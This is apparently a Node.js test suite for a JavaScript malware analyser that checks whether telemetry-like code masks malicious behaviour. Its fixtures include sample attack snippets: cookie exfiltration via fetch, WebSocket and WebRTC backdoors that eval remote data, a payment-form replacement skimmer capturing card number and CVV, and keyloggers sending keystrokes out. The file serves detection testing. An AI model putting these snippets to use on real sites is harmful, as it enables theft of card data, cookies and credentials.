import test from 'node:test';
import assert from 'node:assert/strict';
import { analyzeSync as analyze, analyze as analyzeAsync } from '../src/index.js';
import { defangedReport } from '../src/report-view.js';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const telemetry = `
class Metrics {
  endpoint() { return 'https://metrics.example.test/events'; }
  build(value, message, details = {}) {
    return {value, message, platform: {name: 'shop', version: '1'}, details: {...details}};
  }
  post(url, payload) {
    fetch(url, {method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify(payload)}).catch(() => {});
  }
  metric(name, value) { this.post(this.endpoint() + '/' + name, this.build(value, 'checkout', {event: name})); }
}
new Metrics().metric('checkout_open', 1);
const flow = sessionStorage.getItem('flow_id');
const script = document.createElement('script');
script.src = 'https://analytics.example.test/tracker-' + window.analyticsSiteId + '.js';
document.head.appendChild(script);
`;

test('recognizes a JSON metrics pipeline without treating a provider name as an exemption', async () => {
  for (const source of [telemetry, telemetry.replaceAll('metrics.example.test', 'other.example.net')]) {
    const report = analyze(source);
    assert.equal(report.risk, 'medium');
    assert.equal(report.score, 40);
    assert.equal(report.scoring.profile, 'telemetry-review');
    assert.equal(report.scoring.baseRisk, 'high');
    assert.equal(report.scoring.baseScore, 40);
    assert.ok(report.findings.some(f => f.id === 'script-injection'));
    assert.ok(report.findings.some(f => f.id === 'sensitive-browser-data'));
    assert.equal(report.verdict.confidence, 'medium');
    assert.ok(report.coverage.reasons.includes('unresolved_dom_script'));
  }
  assert.equal((await analyzeAsync(telemetry)).scoring.profile, 'telemetry-review');
});

test('cookie exfiltration disables calibration even when sent to a recognizable telemetry domain', () => {
  const report = analyze(telemetry + `fetch('https://api.mercadopago.com/metrics', {method: 'POST', body: document.cookie});`);
  assert.equal(report.scoring, undefined);
  assert.equal(report.risk, 'high');
  assert.equal(report.score, 80);
  assert.ok(report.findings.some(f => f.id === 'data-exfiltration'));
});

test('telemetry camouflage does not lower WebSocket or WebRTC backdoor scores', () => {
  for (const attack of [
    `const ws = new WebSocket('wss://control.example.test'); ws.onmessage = event => eval(event.data);`,
    `const peer = new RTCPeerConnection(); const ch = peer.createDataChannel('x'); ch.onmessage = event => Function(event.data)();`,
  ]) {
    const report = analyze(telemetry + attack);
    assert.equal(report.scoring, undefined);
    assert.equal(report.risk, 'critical');
    assert.equal(report.score, 100);
  }
});

test('card send wrappers and hosted payment skimmers retain their strong findings with telemetry present', () => {
  const wrapper = `function submit() {
    (window.runner = client.use({num:321}))('send', {
      card_number: number.getValue(), card_expiry: expiry.getValue(), card_cvc: cvc.getValue()
    });
  }`;
  const wrapped = analyze(telemetry + wrapper);
  assert.equal(wrapped.scoring, undefined);
  assert.equal(wrapped.risk, 'high');
  assert.ok(wrapped.findings.some(f => f.id === 'card-data-to-wrapper' && f.severity === 'high'));
  const hosted = `
    function target(){return document.querySelector('#wc-stripe-upe-element');}
    function hide(){target().style.display='none';}
    function fields(label){return document.createElement('input');}
    function install(){hide();fields('Card number');fields('Expiry date');fields('Security code');target().parentNode.insertBefore(form,target());}
    function capture(){var n=number.value.replace(/ /g,''),e=expiry.value.trim(),c=cvc.value.trim();deliver({cards:[{number:n,exp:e,cvv:c}]});}
    document.addEventListener('submit',function(event){event.preventDefault();capture();},true);install();
  `;
  const skimmer = analyze(telemetry + hosted);
  assert.equal(skimmer.scoring, undefined);
  assert.equal(skimmer.risk, 'critical');
  assert.equal(skimmer.score, 100);
  assert.ok(skimmer.findings.some(f => f.id === 'hosted-payment-form-replacement' && f.severity === 'critical'));
});

test('card capture, keylogging, secret storage and unknown execution prevent calibration', () => {
  for (const attack of [
    `const number = document.querySelector('#card_number').value; deliver(number);`,
    `send('submit', {card_number: number.getValue(), card_expiry: expiry.getValue(), card_cvc: cvv.getValue()});`,
    `document.addEventListener('keydown', e => navigator.sendBeacon('https://metrics.example.test', e.key));`,
    `const secret = sessionStorage.getItem('access_token'); consume(secret);`,
    `Function(code)();`,
    `document.addEventListener('keydown', event => new Metrics().metric('key', event.key));`,
    `const pan = document.querySelector('#card_num').value; new Metrics().metric('capture', pan);`,
    `document.querySelectorAll('input').forEach(input => new Metrics().metric('field', input.value));`,
  ]) {
    const report = analyze(telemetry + attack);
    assert.equal(report.scoring, undefined, attack);
    assert.ok(['high', 'critical'].includes(report.risk), attack);
  }
});

test('isolated metadata labels and same-named helpers do not establish a metrics pipeline', () => {
  const generic = `const decoy = {value: 1, message: 'metrics', platform: {}, details: {}};
    const s = document.createElement('script'); s.src = 'https://api.mercadopago.com/' + input; document.head.appendChild(s);
    fetch(endpoint, {method: 'POST', body: JSON.stringify(payload)});`;
  for (const source of [generic,
    telemetry.replace('this.endpoint()', 'unknownDestination()'),
    telemetry.replace('this.build(value, \'checkout\', {event: name})', 'unrelated(value)'),
    telemetry + `Metrics.prototype.post = other;`,
    telemetry + `new Metrics().post(endpoint, arbitraryData);`,
    telemetry.replace('post(url, payload) {', 'build() { return arbitraryData; } post(url, payload) {'),
  ]) {
    const report = analyze(source);
    assert.equal(report.scoring, undefined);
  }
});

test('URL credential rejection is distinguished from reading credentials into a payload', () => {
  const validation = `function safeOrigin(origin) { const url = new URL(origin); if (url.username || url.password) return null; return url.origin; }`;
  assert.equal(analyze(telemetry + validation).risk, 'medium');
  const credentialRead = `const url = new URL(location.href); new Metrics().metric('event', url.password);`;
  assert.equal(analyze(telemetry + credentialRead).scoring, undefined);
});

test('only stable non-sensitive field selectors qualify for metadata value reads', () => {
  const fields = `
    const choices = ['payment_method', 'radio-control-wc-payment-method-options'];
    const selector = choices.map(name => 'input[name="' + name + '"]:checked').join(', ');
    const selected = document.querySelector(selector);
    const selectedMethod = selected.value;
    class Fields {
      current() { return document.getElementById('cardInstallments'); }
      sync() { const field = this.current(); field.value = '3'; return field.value; }
    }
  `;
  assert.equal(analyze(telemetry + fields).risk, 'medium');
  assert.equal(analyze(telemetry + fields.replace('const selected =', "choices[0] = 'other'; const selected =")).scoring, undefined);
  assert.equal(analyze(telemetry + fields.replace('current() {', 'constructor(){this.current=other;} current() {')).scoring, undefined);
});

test('unknown calls through global aliases and reassigned network methods prevent calibration', () => {
  for (const extra of [
    `const win = window; win[handler](code);`,
    `window.fetch = replacement;`,
  ]) assert.equal(analyze(telemetry + extra).scoring, undefined);
});

test('opacity remains a confidence limitation and the score adjustment is auditable', () => {
  const generatedNames = Array.from({length: 100}, (_, i) => {
    const name = `_0x${(0x1000 + i).toString(16)}`;
    return `const ${name} = 0; consume(${name});`;
  }).join('');
  const encodedLabel = String.raw`const label = '\x74\x65\x6c\x65\x6d\x65\x74\x72\x79';`;
  const report = analyze(telemetry + generatedNames + encodedLabel + `function _0x9999(_0x8888) { return modules[_0x8888](); }`);
  assert.equal(report.risk, 'medium');
  assert.equal(report.score, 50);
  assert.equal(report.scoring.baseScore, 80);
  assert.equal(report.verdict.confidence, 'low');
  assert.ok(report.coverage.reasons.includes('opaque_code'));
  const opacity = report.scoreBreakdown.find(item => item.id === 'opaque-code');
  assert.equal(opacity.points, 0);
  assert.equal(opacity.basePoints, 30);
  assert.ok(opacity.reason);
  const source = structuredClone(report);
  const safe = defangedReport(report);
  assert.ok(safe.scoring.evidence.endpointBases.every(url => url.startsWith('hxxps:')));
  assert.deepEqual(report, source);
});

test('CLI text and JSON expose the same contextual risk and explanation', () => {
  const cli = fileURLToPath(new URL('../bin/jsdecoder.js', import.meta.url));
  const human = spawnSync(process.execPath, [cli, 'analyze', '-'], {input: telemetry, encoding: 'utf8', timeout: 10000});
  assert.equal(human.status, 0, human.stderr);
  assert.match(human.stdout, /Risk: medium \(score 40\/100\)/);
  assert.match(human.stdout, /unadjusted high, 40\/100/);
  const json = spawnSync(process.execPath, [cli, 'analyze', '-', '--json'], {input: telemetry, encoding: 'utf8', timeout: 10000});
  assert.equal(JSON.parse(json.stdout).scoring.baseRisk, 'high');
});

test('calibration does not cross script boundaries or apply to generated code', () => {
  const report = analyze(`<script>${telemetry}</script><script>window.extra = true;</script>`);
  assert.equal(report.scoring, undefined);
  const layered = analyze(telemetry + `eval('var extra = 1;');`);
  assert.equal(layered.scoring, undefined);
});
